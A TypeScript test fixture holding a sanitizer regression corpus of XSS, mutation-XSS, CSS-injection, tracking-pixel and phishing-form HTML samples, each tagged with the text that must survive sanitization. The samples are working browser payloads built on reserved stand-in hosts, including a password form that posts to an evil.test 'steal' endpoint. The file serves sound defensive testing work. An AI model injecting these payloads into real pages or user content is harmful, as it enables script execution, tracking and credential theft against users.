/**
 * Sanitizer attack corpus: 167 synthetic XSS, mXSS, CSS-injection and email
 * tracking samples written for an HTML sanitizer. Carried over unchanged
 * (ids and categories added) from the retired TypeScript backend so the Rust
 * sanitizer keeps the same regression suite.
 *
 * Every host is a reserved name (example.com, example.org, *.test, *.invalid).
 * Unlike `hostile.ts` (messages with sentinel URLs for renderer tests), these
 * are bare HTML fragments, usually without any URL that could be dereferenced.
 * `sanitizer-invariants.ts` states what sanitized output must satisfy.
 */

export type SanitizerCategory =
  | 'scripts'
  | 'event-handlers'
  | 'link-schemes'
  | 'svg-mathml'
  | 'css'
  | 'resources-tracking'
  | 'forms-phishing'
  | 'mxss-parsing';

export interface SanitizerSample {
  /** Section of the corpus the sample belongs to. */
  category: SanitizerCategory;
  /** Original human-readable name; unique. */
  name: string;
  html: string;
  /** Remote image sources the sanitizer must count as blocked. */
  blockedRemote?: number;
  /** Visible text that must survive (benign content around the payload). */
  keepsText?: string[];
  /** Text that must not survive as text either (e.g. script bodies). */
  dropsText?: string[];
}

export interface SanitizerCorpusEntry extends SanitizerSample {
  /** Stable id: `sanitizer-` plus the slugified name. */
  id: string;
}

const NUL = String.fromCharCode(0);

const SAMPLES: SanitizerSample[] = [
  // ------------------------------------------------------------ scripts
  {
    category: 'scripts',
    name: 'plain script',
    html: '<p>Hello</p><script>alert(1)</script>',
    keepsText: ['Hello'],
    dropsText: ['alert(1)'],
  },
  {
    category: 'scripts',
    name: 'script uppercase',
    html: '<SCRIPT SRC=https://evil.test/x.js></SCRIPT><p>ok</p>',
    keepsText: ['ok'],
  },
  {
    category: 'scripts',
    name: 'script with attributes split',
    html: '<script\ntype="text/javascript">alert(1)</script\n>',
    dropsText: ['alert'],
  },
  { category: 'scripts', name: 'script in attribute-looking text', html: '<p title="<script>alert(1)</script>">t</p>' },
  { category: 'scripts', name: 'nested script fragments', html: '<scr<script>ipt>alert(1)</scr</script>ipt>' },
  {
    category: 'scripts',
    name: 'script in head',
    html: '<html><head><script>alert(1)</script></head><body>B</body></html>',
    keepsText: ['B'],
    dropsText: ['alert'],
  },
  {
    category: 'scripts',
    name: 'script after body',
    html: '<body>x</body><script>alert(1)</script>',
    dropsText: ['alert'],
  },
  { category: 'scripts', name: 'script with NUL', html: `<scr${NUL}ipt>alert(1)</scr${NUL}ipt>` },
  { category: 'scripts', name: 'unterminated script', html: '<p>a</p><script>alert(1)', dropsText: ['alert'] },
  {
    category: 'scripts',
    name: 'script inside table',
    html: '<table><tr><td><script>alert(1)</script>cell</td></tr></table>',
    keepsText: ['cell'],
    dropsText: ['alert'],
  },

  // ---------------------------------------------------- event handlers
  { category: 'event-handlers', name: 'img onerror', html: '<img src=x onerror=alert(1)>' },
  { category: 'event-handlers', name: 'img onerror no quotes slash', html: '<img/src/onerror=alert(1)>' },
  { category: 'event-handlers', name: 'body onload', html: '<body onload=alert(1)><p>x</p></body>' },
  {
    category: 'event-handlers',
    name: 'div onmouseover',
    html: '<div onmouseover="alert(1)" style="width:100%;height:100%">hover</div>',
    keepsText: ['hover'],
  },
  {
    category: 'event-handlers',
    name: 'handler with newline',
    html: '<a href="https://example.com/" on\nclick="alert(1)">x</a>',
  },
  { category: 'event-handlers', name: 'handler uppercase', html: '<p ONCLICK="alert(1)">p</p>' },
  {
    category: 'event-handlers',
    name: 'details ontoggle',
    html: '<details open ontoggle=alert(1)><summary>s</summary>d</details>',
  },
  { category: 'event-handlers', name: 'video onerror', html: '<video><source onerror="alert(1)"></video>' },
  { category: 'event-handlers', name: 'marquee onstart', html: '<marquee onstart=alert(1)>m</marquee>' },
  { category: 'event-handlers', name: 'input autofocus onfocus', html: '<input autofocus onfocus=alert(1)>' },

  // ------------------------------------------------ javascript: links
  { category: 'link-schemes', name: 'javascript href', html: '<a href="javascript:alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href uppercase', html: '<a href="JaVaScRiPt:alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href leading space', html: '<a href="  javascript:alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href tab', html: '<a href="java\tscript:alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href entity tab', html: '<a href="jav&#x09;ascript:alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href entity newline', html: '<a href="jav&#x0A;ascript:alert(1)">x</a>' },
  {
    category: 'link-schemes',
    name: 'javascript href decimal entities',
    html: '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
  },
  {
    category: 'link-schemes',
    name: 'javascript href hex entities no semicolon',
    html: '<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A;alert(1)">x</a>',
  },
  {
    category: 'link-schemes',
    name: 'javascript href padded entities',
    html: '<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert(1)">x</a>',
  },
  { category: 'link-schemes', name: 'javascript href colon entity', html: '<a href="javascript&colon;alert(1)">x</a>' },
  { category: 'link-schemes', name: 'javascript href NUL', html: `<a href="java${NUL}script:alert(1)">x</a>` },
  {
    category: 'link-schemes',
    name: 'javascript href control char prefix',
    html: '<a href="&#x01;javascript:alert(1)">x</a>',
  },
  { category: 'link-schemes', name: 'vbscript href', html: '<a href="vbscript:msgbox(1)">x</a>' },
  {
    category: 'link-schemes',
    name: 'data html href',
    html: '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  },
  { category: 'link-schemes', name: 'file href', html: '<a href="file:///etc/passwd">x</a>' },
  { category: 'link-schemes', name: 'blob href', html: '<a href="blob:https://example.com/uuid">x</a>' },
  {
    category: 'link-schemes',
    name: 'unknown scheme href',
    html: '<a href="ms-settings:privacy">x</a><a href="intent://x#Intent;end">y</a>',
  },
  {
    category: 'link-schemes',
    name: 'relative href resolves to app origin',
    html: '<a href="/api/v1/messages/delete">x</a><a href="../logout">y</a>',
  },
  { category: 'link-schemes', name: 'protocol-relative href', html: '<a href="//evil.test/x">x</a>' },
  { category: 'link-schemes', name: 'fragment href', html: '<a href="#top">top</a>' },
  {
    category: 'link-schemes',
    name: 'target blank and window.opener',
    html: '<a href="https://example.com/" target="_blank" rel="opener">x</a>',
  },
  {
    category: 'link-schemes',
    name: 'ping tracking',
    html: '<a href="https://example.com/" ping="https://tracker.test/ping">x</a>',
  },
  {
    category: 'link-schemes',
    name: 'area href javascript',
    html: '<map name=m><area href="javascript:alert(1)" shape=rect coords=0,0,10,10></map>',
  },
  {
    category: 'link-schemes',
    name: 'form action javascript',
    html: '<form action="javascript:alert(1)"><button>go</button></form>',
  },
  { category: 'link-schemes', name: 'button formaction', html: '<button formaction="javascript:alert(1)">x</button>' },

  // ------------------------------------------------------ svg / mathml
  { category: 'svg-mathml', name: 'svg onload', html: '<svg onload=alert(1)>' },
  { category: 'svg-mathml', name: 'svg script', html: '<svg><script>alert(1)</script></svg>', dropsText: ['alert'] },
  {
    category: 'svg-mathml',
    name: 'svg xlink href',
    html: '<svg><a xlink:href="javascript:alert(1)"><text x=20 y=20>XSS</text></a></svg>',
  },
  {
    category: 'svg-mathml',
    name: 'svg animate href',
    html: '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>X</text></a></svg>',
  },
  { category: 'svg-mathml', name: 'svg use external', html: '<svg><use href="https://evil.test/sprite.svg#x"/></svg>' },
  {
    category: 'svg-mathml',
    name: 'svg foreignObject',
    html: '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>',
  },
  { category: 'svg-mathml', name: 'svg style breakout', html: '<svg><style><img src=x onerror=alert(1)></style></svg>' },
  { category: 'svg-mathml', name: 'math href', html: '<math href="javascript:alert(1)">CLICK</math>' },
  {
    category: 'svg-mathml',
    name: 'math mtext mglyph mxss',
    html: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  },
  {
    category: 'svg-mathml',
    name: 'math annotation-xml',
    html: '<math><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml></math>',
  },
  {
    category: 'svg-mathml',
    name: 'svg desc html integration point',
    html: '<svg><desc><img src=x onerror=alert(1)></desc></svg>',
  },
  {
    category: 'svg-mathml',
    name: 'namespace confusion form math',
    html: '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
  },
  {
    category: 'svg-mathml',
    name: 'namespace confusion svg p',
    html: '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
  },
  {
    category: 'svg-mathml',
    name: 'xml namespace attributes',
    html: '<p xmlns:x="https://evil.test" x:onclick="alert(1)">p</p>',
  },

  // ------------------------------------------------------------- CSS
  {
    category: 'css',
    name: 'style block import',
    html: '<style>@import url("https://evil.test/x.css");</style><p>t</p>',
    keepsText: ['t'],
  },
  {
    category: 'css',
    name: 'style block url',
    html: '<style>body{background:url(https://tracker.test/open.gif)}</style><p>t</p>',
  },
  {
    category: 'css',
    name: 'style escaped url',
    html: '<style>body{background:u\\72l(https://tracker.test/x)}</style>',
  },
  {
    category: 'css',
    name: 'inline style url',
    html: '<div style="background:url(https://tracker.test/open.gif)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style escaped url',
    html: '<div style="background-image:u\\72l(https://tracker.test/x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style comment split url',
    html: '<div style="background:u/**/rl(https://tracker.test/x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style entity url',
    html: '<div style="background:&#117;rl(https://tracker.test/x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style url uppercase spaced',
    html: '<div style="background: URL ( \'https://tracker.test/x\' )">x</div>',
  },
  {
    category: 'css',
    name: 'inline style image-set',
    html: '<div style="background-image:image-set(\'https://tracker.test/x\' 1x)">x</div>',
  },
  { category: 'css', name: 'inline style expression', html: '<div style="width:expression(alert(1))">x</div>' },
  {
    category: 'css',
    name: 'inline style escaped expression',
    html: '<div style="width:exp\\72ession(alert(1))">x</div>',
  },
  { category: 'css', name: 'inline style behavior', html: '<div style="behavior:url(x.htc)">x</div>' },
  {
    category: 'css',
    name: 'inline style moz-binding',
    html: '<div style="-moz-binding:url(https://evil.test/x.xml#x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style position fixed overlay',
    html: '<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background:#fff">Your session expired</div>',
    keepsText: ['Your session expired'],
  },
  {
    category: 'css',
    name: 'inline style position absolute',
    html: '<div style="position:absolute;top:-500px">x</div>',
  },
  { category: 'css', name: 'inline style sticky', html: '<div style="position:sticky;top:0">x</div>' },
  {
    category: 'css',
    name: 'inline style negative margin',
    html: '<div style="margin-top:-10000px;margin-left:-9999px">x</div>',
  },
  {
    category: 'css',
    name: 'inline style transform',
    html: '<div style="transform:translate(-100px,-100px) scale(50)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style font-face',
    html: '<div style="font-family:\'Evil\';src:url(https://evil.test/font.woff)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style custom property',
    html: '<div style="--x:url(https://tracker.test/x);background:var(--x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style list-style-image',
    html: '<ul style="list-style-image:url(https://tracker.test/x)"><li>i</li></ul>',
  },
  {
    category: 'css',
    name: 'inline style border-image',
    html: '<div style="border-image:url(https://tracker.test/x) 30 round">x</div>',
  },
  {
    category: 'css',
    name: 'inline style content attr',
    html: '<div style="content:url(https://tracker.test/x)">x</div>',
  },
  {
    category: 'css',
    name: 'inline style unclosed',
    html: '<div style="color:red;background:url(https://tracker.test/x">x</div>',
  },
  {
    category: 'css',
    name: 'inline style breaking attribute',
    html: '<div style="color:red&quot; onclick=&quot;alert(1)">x</div>',
  },
  { category: 'css', name: 'link stylesheet', html: '<link rel=stylesheet href="https://evil.test/x.css"><p>t</p>' },
  {
    category: 'css',
    name: 'remote web font in style block',
    html: '<style>@font-face{font-family:x;src:url(https://fonts.example.com/x.woff2)}</style><p style="font-family:x">t</p>',
  },
  {
    category: 'css',
    name: 'css import in inline style',
    html: '<div style="@import \'https://evil.test/x.css\';color:red">x</div>',
  },

  // ------------------------------------------------ resources / tracking
  {
    category: 'resources-tracking',
    name: 'tracking pixel',
    html: '<p>Hi</p><img src="https://tracker.test/open?id=123" width="1" height="1" alt="">',
    blockedRemote: 1,
    keepsText: ['Hi'],
  },
  {
    category: 'resources-tracking',
    name: 'http image',
    html: '<img src="http://images.example.com/logo.png" alt="Logo">',
    blockedRemote: 1,
  },
  { category: 'resources-tracking', name: 'protocol relative image', html: '<img src="//tracker.test/p.gif">', blockedRemote: 1 },
  {
    category: 'resources-tracking',
    name: 'srcset tracking',
    html: '<img srcset="https://tracker.test/a.png 1x, https://tracker.test/b.png 2x" alt="a">',
  },
  {
    category: 'resources-tracking',
    name: 'lazy data-src',
    html: '<img data-src="https://tracker.test/lazy.png" loading="lazy" alt="l">',
  },
  {
    category: 'resources-tracking',
    name: 'lowsrc dynsrc',
    html: '<img lowsrc="https://tracker.test/l.png" dynsrc="https://tracker.test/d.avi">',
  },
  {
    category: 'resources-tracking',
    name: 'background attribute table',
    html: '<table background="https://tracker.test/bg.png"><tr><td background="https://tracker.test/td.png">c</td></tr></table>',
    keepsText: ['c'],
  },
  { category: 'resources-tracking', name: 'body background', html: '<body background="https://tracker.test/bg.png">b</body>' },
  { category: 'resources-tracking', name: 'input image', html: '<input type="image" src="https://tracker.test/i.png">' },
  {
    category: 'resources-tracking',
    name: 'picture source',
    html: '<picture><source srcset="https://tracker.test/s.webp"><img src="https://tracker.test/i.png" alt="p"></picture>',
    blockedRemote: 1,
  },
  {
    category: 'resources-tracking',
    name: 'video poster',
    html: '<video poster="https://tracker.test/poster.png" src="https://tracker.test/v.mp4"></video>',
  },
  {
    category: 'resources-tracking',
    name: 'audio source',
    html: '<audio autoplay><source src="https://tracker.test/a.mp3"></audio>',
  },
  {
    category: 'resources-tracking',
    name: 'object data',
    html: '<object data="https://evil.test/x.swf" type="application/x-shockwave-flash"></object>',
  },
  { category: 'resources-tracking', name: 'embed src', html: '<embed src="https://evil.test/x.swf">' },
  { category: 'resources-tracking', name: 'applet', html: '<applet code="Evil.class" codebase="https://evil.test/"></applet>' },
  { category: 'resources-tracking', name: 'iframe src', html: '<iframe src="https://evil.test/"></iframe>' },
  { category: 'resources-tracking', name: 'iframe srcdoc', html: '<iframe srcdoc="<script>alert(1)</script>"></iframe>' },
  { category: 'resources-tracking', name: 'frameset', html: '<frameset><frame src="https://evil.test/"></frameset>' },
  { category: 'resources-tracking', name: 'meta refresh', html: '<meta http-equiv="refresh" content="0;url=https://evil.test/">' },
  {
    category: 'resources-tracking',
    name: 'meta refresh in body',
    html: '<p>a</p><meta http-equiv="refresh" content="0;url=javascript:alert(1)"><p>b</p>',
    keepsText: ['a', 'b'],
  },
  { category: 'resources-tracking', name: 'base hijack', html: '<base href="https://evil.test/"><a href="/login">login</a>' },
  {
    category: 'resources-tracking',
    name: 'link prefetch',
    html: '<link rel="prefetch" href="https://tracker.test/p"><link rel="dns-prefetch" href="//tracker.test">',
  },
  {
    category: 'resources-tracking',
    name: 'img data svg',
    html: '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
  },
  { category: 'resources-tracking', name: 'img data html', html: '<img src="data:text/html,<script>alert(1)</script>">' },
  { category: 'resources-tracking', name: 'img javascript src', html: '<img src="javascript:alert(1)">' },
  {
    category: 'resources-tracking',
    name: 'img fake png data',
    html: '<img src="data:image/png;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
  },
  { category: 'resources-tracking', name: 'img unknown cid', html: '<img src="cid:not-supplied@example.com" alt="missing">' },
  { category: 'resources-tracking', name: 'img file src', html: '<img src="file:///C:/Windows/win.ini">' },
  { category: 'resources-tracking', name: 'img relative src', html: '<img src="/api/v1/avatar">' },
  {
    category: 'resources-tracking',
    name: 'usemap ismap',
    html: '<img usemap="#m" ismap alt="x"><map name="m"><area href="https://example.com/"></map>',
  },
  { category: 'resources-tracking', name: 'xml stylesheet PI', html: '<?xml-stylesheet href="https://evil.test/x.xsl"?><p>t</p>' },

  // ------------------------------------------------ forms / phishing
  {
    category: 'forms-phishing',
    name: 'credential form',
    html: '<form action="https://evil.test/steal" method="post"><input name="password" type="password"><button>Sign in</button></form><p>after</p>',
    keepsText: ['after'],
  },
  {
    category: 'forms-phishing',
    name: 'select textarea',
    html: '<select><option>a</option></select><textarea>secret</textarea>',
  },
  { category: 'forms-phishing', name: 'dialog', html: '<dialog open>Fake system dialog</dialog>' },
  { category: 'forms-phishing', name: 'isindex', html: '<isindex action="javascript:alert(1)" type=image>' },
  { category: 'forms-phishing', name: 'keygen', html: '<keygen autofocus onfocus=alert(1)>' },

  // ----------------------------------------------------- mXSS / parsing
  {
    category: 'mxss-parsing',
    name: 'noscript breakout',
    html: '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  },
  { category: 'mxss-parsing', name: 'title breakout', html: '<title><img src=x onerror=alert(1)></title>' },
  { category: 'mxss-parsing', name: 'textarea breakout', html: '<textarea><img src=x onerror=alert(1)></textarea>' },
  { category: 'mxss-parsing', name: 'xmp breakout', html: '<xmp><img src=x onerror=alert(1)></xmp>' },
  { category: 'mxss-parsing', name: 'noembed breakout', html: '<noembed><img src=x onerror=alert(1)></noembed>' },
  { category: 'mxss-parsing', name: 'noframes breakout', html: '<noframes><img src=x onerror=alert(1)></noframes>' },
  { category: 'mxss-parsing', name: 'iframe text breakout', html: '<iframe><img src=x onerror=alert(1)></iframe>' },
  { category: 'mxss-parsing', name: 'plaintext', html: '<plaintext><img src=x onerror=alert(1)>' },
  { category: 'mxss-parsing', name: 'template content', html: '<template><img src=x onerror=alert(1)></template>' },
  { category: 'mxss-parsing', name: 'comment breakout', html: '<!-- --!><img src=x onerror=alert(1)> -->' },
  {
    category: 'mxss-parsing',
    name: 'comment with conditional',
    html: '<!--[if gte mso 9]><img src="https://tracker.test/mso.png"><![endif]--><p>t</p>',
  },
  {
    category: 'mxss-parsing',
    name: 'downlevel revealed conditional',
    html: '<![if !mso]><img src="https://tracker.test/x.png"><![endif]>',
    blockedRemote: 1,
  },
  { category: 'mxss-parsing', name: 'CDATA', html: '<![CDATA[<img src=x onerror=alert(1)>]]>' },
  { category: 'mxss-parsing', name: 'CDATA in svg', html: '<svg><![CDATA[</svg><img src=x onerror=alert(1)>]]></svg>' },
  {
    category: 'mxss-parsing',
    name: 'unclosed attribute quote',
    html: '<a href="https://example.com/ title=x>click</a><img src=x onerror=alert(1)>',
  },
  { category: 'mxss-parsing', name: 'backtick attribute', html: '<img src=`x` onerror=`alert(1)`>' },
  { category: 'mxss-parsing', name: 'attribute without space', html: '<img src="x"onerror="alert(1)">' },
  { category: 'mxss-parsing', name: 'slash separator', html: '<img/onerror="alert(1)"src=x>' },
  { category: 'mxss-parsing', name: 'misnested formatting', html: '<b><i><a href="https://example.com/"><p>x</b>y</i>z</a>' },
  {
    category: 'mxss-parsing',
    name: 'table foster parenting',
    html: '<table><img src=x onerror=alert(1)><tr><td>c</td></tr></table>',
  },
  {
    category: 'mxss-parsing',
    name: 'nested anchors',
    html: '<a href="https://example.com/a"><a href="javascript:alert(1)">x</a></a>',
  },
  {
    category: 'mxss-parsing',
    name: 'select style mxss',
    html: '<select><style></select><img src=x onerror=alert(1)></style></select>',
  },
  {
    category: 'mxss-parsing',
    name: 'style attribute entity breakout',
    html: '<p style="&lt;/p&gt;&lt;img src=x onerror=alert(1)&gt;">p</p>',
  },
  { category: 'mxss-parsing', name: 'double encoded entities', html: '<a href="&amp;#106;avascript:alert(1)">x</a>' },
  { category: 'mxss-parsing', name: 'utf7 style', html: '+ADw-script+AD4-alert(1)+ADw-/script+AD4-' },
  {
    category: 'mxss-parsing',
    name: 'html in alt',
    html: '<img alt="<script>alert(1)</script>" src="https://tracker.test/x">',
    blockedRemote: 1,
  },
  {
    category: 'mxss-parsing',
    name: 'null bytes everywhere',
    html: `<im${NUL}g s${NUL}rc=x on${NUL}error=alert(1)><p>a${NUL}b</p>`,
  },
  { category: 'mxss-parsing', name: 'bidi override in link text', html: '<a href="https://example.com/">\u202Egnp.exe</a>' },
  { category: 'mxss-parsing', name: 'unicode escapes in tag', html: '<\u0073cript>alert(1)</\u0073cript>' },
  { category: 'mxss-parsing', name: 'fullwidth script', html: '\uFF1Cscript\uFF1Ealert(1)\uFF1C/script\uFF1E' },
  { category: 'mxss-parsing', name: 'is attribute', html: '<p is="evil-element">x</p>' },
  {
    category: 'mxss-parsing',
    name: 'id and class clobbering',
    html: '<a id="location" name="cookie" class="x" href="https://example.com/">x</a>',
  },
  { category: 'mxss-parsing', name: 'popover', html: '<div popover id=p>x</div><button popovertarget=p>b</button>' },
  { category: 'mxss-parsing', name: 'contenteditable', html: '<div contenteditable autofocus tabindex=1>x</div>' },
  { category: 'mxss-parsing', name: 'portal', html: '<portal src="https://evil.test/"></portal>' },
  {
    category: 'mxss-parsing',
    name: 'object in table',
    html: '<table><tr><td><object data="https://evil.test/x"></object></td></tr></table>',
  },
  {
    category: 'mxss-parsing',
    name: 'html with doctype and head meta',
    html: '<!DOCTYPE html><html><head><meta charset="utf-8"><base href="https://evil.test/"><title>t</title></head><body><p>body</p></body></html>',
    keepsText: ['body'],
  },
  {
    category: 'mxss-parsing',
    name: 'deep nesting',
    html: `${'<div>'.repeat(5000)}deep${'</div>'.repeat(5000)}`,
    keepsText: ['deep'],
  },
  {
    category: 'mxss-parsing',
    name: 'deep table nesting',
    html: `${'<table><tr><td>'.repeat(400)}cell${'</td></tr></table>'.repeat(400)}`,
    keepsText: ['cell'],
  },
  { category: 'mxss-parsing', name: 'many anchors', html: '<a href="https://example.com/">x</a>'.repeat(3000) },
  { category: 'mxss-parsing', name: 'long attribute', html: `<p title="${'a'.repeat(200_000)}">t</p>` },
  {
    category: 'mxss-parsing',
    name: 'gmail style quote',
    html: '<div>Thanks!</div><div class="gmail_quote"><div class="gmail_attr">On Mon, Jan 5, 2026 at 9:00 AM Ann &lt;ann@example.com&gt; wrote:<br></div><blockquote class="gmail_quote">Earlier text <img src="https://tracker.test/q.png"></blockquote></div>',
    blockedRemote: 1,
    keepsText: ['Thanks!'],
  },
  {
    category: 'mxss-parsing',
    name: 'outlook reply header',
    html: '<div>New</div><div id="appendonsend"></div><hr><div id="divRplyFwdMsg"><b>From:</b> Bob</div><div>old body</div>',
    keepsText: ['New'],
  },
  {
    category: 'mxss-parsing',
    name: 'preheader padding',
    html: '<div style="display:none;max-height:0;overflow:hidden">Preview &zwnj;&nbsp;&zwnj;&nbsp;&zwnj;&nbsp;</div><p>Content</p>',
    keepsText: ['Content'],
  },
];

const slug = (name: string) =>
  name
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, '-')
    .replace(/^-+|-+$/g, '');

/** The corpus with stable ids, in the original order. */
export function sanitizerCorpus(): SanitizerCorpusEntry[] {
  const seen = new Set<string>();
  return SAMPLES.map((sample) => {
    const id = `sanitizer-${slug(sample.name)}`;
    if (seen.has(id)) throw new Error(`duplicate sanitizer corpus id ${id}`);
    seen.add(id);
    return { id, ...sample };
  });
}
